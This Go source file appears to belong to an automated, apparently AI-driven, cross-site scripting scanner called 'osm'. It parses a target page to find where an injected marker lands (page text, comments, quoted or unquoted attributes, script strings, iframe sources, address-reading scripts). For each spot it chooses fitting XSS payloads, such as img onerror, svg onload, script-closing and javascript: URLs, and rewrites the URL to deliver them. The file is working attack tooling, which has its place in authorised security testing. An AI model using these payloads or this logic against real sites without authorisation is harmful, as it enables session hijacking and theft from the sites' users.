package tools

import (
	"net/url"
	"regexp"
	"slices"
	"strings"
)

// Where a payload landed in a page, and what runs there by itself: osm opens the page and never clicks.
// The page is the target's text, so everything here has to end and stay in bounds whatever it says.

var domRE = regexp.MustCompile(`\blocation\b|URLSearchParams|document\.(URL|documentURI|referrer)|window\.name`)
var keyRE = regexp.MustCompile(`^[\w/?&.\[\]-]*=`)

// fitting names the places script stands in the page viewURL gave, and up to three payloads that fit them. What the
// model has tried is left out, and what needs a < where the target changes it.
func fitting(page, script, viewURL, body string) (places, tries []string) {
	if strings.HasPrefix(page, "HTTP/") {
		page = strings.ReplaceAll(page, "\r\n", "\n")
		_, page, _ = strings.Cut(page, "\n\n")
	}
	value := given(viewURL, body)
	before, _, _ := strings.Cut(value, marker)
	add := func(place string, payloads ...string) {
		if !slices.Contains(places, place) {
			places = append(places, place)
		}
		for _, p := range payloads {
			if p != value && !slices.Contains(tries, p) {
				tries = append(tries, p)
			}
		}
	}
	at := strings.Index(page, script)
	if at < 0 {
		if _, frag, _ := strings.Cut(viewURL, "#"); strings.Contains(frag, "osm") || domRE.MatchString(page) {
			add("what a script of the page makes of the address", "<img src=x onerror={{osm}}>", `"><img src=x onerror={{osm}}>`, "javascript:{{osm}}")
		}
		return places, tries
	}
	for range 5 { // a page may repeat it
		start, whole := at-len(before), true
		if start < 0 || page[start:at] != before {
			start, whole = at, false
		}
		place, payloads := landing(page, start)
		if !whole && strings.Contains(before, "<") {
			place += ", with < changed on the way"
			payloads = slices.DeleteFunc(payloads, func(p string) bool { return strings.Contains(p, "<") })
		}
		add(place, payloads...)
		next := strings.Index(page[at+len(script):], script)
		if next < 0 {
			break
		}
		at += len(script) + next
	}
	return places, tries[:min(len(tries), 3)]
}

// landing reads the page up to at, as a browser would, and says what at stands in.
func landing(page string, at int) (string, []string) {
	for i := 0; ; {
		lt := strings.IndexByte(page[i:], '<')
		if lt < 0 || i+lt >= at {
			return "the page's text", []string{"<img src=x onerror={{osm}}>", "<svg/onload={{osm}}>"}
		}
		i += lt
		if strings.HasPrefix(page[i:], "<!--") {
			end := strings.Index(page[i+4:], "-->")
			if end < 0 || i+4+end >= at {
				return "an HTML comment", []string{"--><svg/onload={{osm}}>"}
			}
			i += 4 + end + 3
			continue
		}
		if i+1 == len(page) || !letter(page[i+1]) {
			i++
			continue
		}
		name, end, place, payloads := tag(page, i, at)
		if place != "" {
			return place, payloads
		}
		i = end
		switch name {
		case "script", "style", "textarea", "title", "xmp", "iframe", "noembed", "noframes":
			for end < len(page) && !(page[end] == '<' && closes(page[end:], name)) {
				end++
			}
			if at > end {
				i = end
				continue
			}
			out := "</" + name + "><svg/onload={{osm}}>"
			if name != "script" {
				return "a <" + name + ">", []string{out}
			}
			switch q := quote(page[i:at]); q {
			case 0:
				return "a script's code", []string{"({{osm}})", out}
			case '/':
				return "a comment in a script", []string{out}
			case '`':
				return "a ` string in a script", []string{"${" + marker + "}", out}
			default:
				return "a " + string(q) + " string in a script", []string{string(q) + "-({{osm}})-" + string(q), out}
			}
		}
	}
}

// tag reads the tag at page[i], and says what at stands in when that is inside it. end: just past the tag.
func tag(page string, i, at int) (name string, end int, place string, payloads []string) {
	ends := func(c byte) bool { return space(c) || c == '>' }
	p := i + 1
	for p < len(page) && !ends(page[p]) && page[p] != '/' {
		p++
	}
	name = strings.ToLower(page[i+1 : p])
	for {
		for p < len(page) && (space(page[p]) || page[p] == '/') {
			p++
		}
		if p > at || p == len(page) {
			break
		}
		if page[p] == '>' {
			return name, p + 1, "", nil
		}
		from := p
		for p++; p < len(page) && !ends(page[p]) && page[p] != '=' && page[p] != '/'; {
			p++
		}
		attr := strings.ToLower(page[from:p])
		if at < p {
			break
		}
		for p < len(page) && space(page[p]) {
			p++
		}
		if p == len(page) || page[p] != '=' {
			continue
		}
		for p++; p < len(page) && space(page[p]); {
			p++
		}
		if p == len(page) {
			break
		}
		var link []string // the frame loads it by itself; a link would need a click
		if name == "iframe" && attr == "src" {
			link = []string{"javascript:{{osm}}"}
		}
		if q := page[p]; q == '"' || q == '\'' {
			p++
			n := strings.IndexByte(page[p:], q)
			if n < 0 {
				n = len(page) - p
			}
			if at >= p && at <= p+n {
				return name, 0, "the " + attr + " attribute, in " + string(q), append(link, string(q)+"><svg/onload={{osm}}>", string(q)+" autofocus onfocus={{osm}} x="+string(q))
			}
			p = min(p+n+1, len(page))
			continue
		}
		from = p
		for p < len(page) && !ends(page[p]) {
			p++
		}
		if at >= from && at <= p {
			return name, 0, "the " + attr + " attribute, without quotes", append(link, "x><svg/onload={{osm}}>", "x autofocus onfocus={{osm}}")
		}
	}
	return name, 0, "a tag, between its attributes", []string{"><svg/onload={{osm}}>", "autofocus onfocus={{osm}}"}
}

// quote says what a script is in at its end: a string (its quote), a comment ('/') or code (0).
// shortcut: a regular expression with a quote in it is taken for a string; the payload that closes the script fits both.
func quote(js string) byte {
	var in byte
	for i := 0; i < len(js); i++ {
		switch c := js[i]; {
		case in != 0:
			if c == '\\' {
				i++
			} else if c == in || c == '\n' && in != '`' {
				in = 0
			}
		case c == '"' || c == '\'' || c == '`':
			in = c
		case strings.HasPrefix(js[i:], "//"), strings.HasPrefix(js[i:], "/*"):
			until := map[byte]string{'/': "\n", '*': "*/"}[js[i+1]]
			n := strings.Index(js[i+2:], until)
			if n < 0 {
				return '/'
			}
			i += 2 + n + len(until) - 1
		}
	}
	return in
}

func letter(c byte) bool { return c|0x20 >= 'a' && c|0x20 <= 'z' }
func space(c byte) bool  { return strings.IndexByte(" \t\n\r\f", c) >= 0 }

func closes(s, name string) bool {
	return len(s) >= 2+len(name) && s[1] == '/' && strings.EqualFold(s[2:2+len(name)], name)
}

// given is the whole value the model put the marker in, as the target reads it.
func given(viewURL, body string) string {
	addr, frag, _ := strings.Cut(viewURL, "#")
	_, query, _ := strings.Cut(addr, "?")
	for _, part := range append(strings.Split(query+"&"+body, "&"), frag, body) {
		if _, v, ok := strings.Cut(part, "="); ok && keyRE.MatchString(part) {
			part = v
		}
		s, err := url.QueryUnescape(part)
		if err != nil {
			s = part
		}
		if strings.Contains(s, marker) {
			return s
		}
	}
	return ""
}

// instead is viewURL with payload as the value that holds the marker; "" when that is neither in the query nor after the #.
func instead(viewURL, payload string) string {
	addr, frag, hasFrag := strings.Cut(viewURL, "#")
	path, query, _ := strings.Cut(addr, "?")
	payload = strings.ReplaceAll(url.QueryEscape(payload), "+", "%20") // a script that reads the address keeps a +
	swap := func(part string) (string, bool) {
		if !strings.Contains(part, marker) && !strings.Contains(part, url.QueryEscape(marker)) {
			return part, false
		}
		return keyRE.FindString(part) + payload, true
	}
	done := false
	parts := strings.Split(query, "&")
	for i := range parts {
		var ok bool
		parts[i], ok = swap(parts[i])
		done = done || ok
	}
	if hasFrag {
		var ok bool
		frag, ok = swap(frag)
		done = done || ok
		frag = "#" + frag
	}
	if !done {
		return ""
	}
	if query = strings.Join(parts, "&"); query != "" {
		path += "?"
	}
	return path + query + frag
}
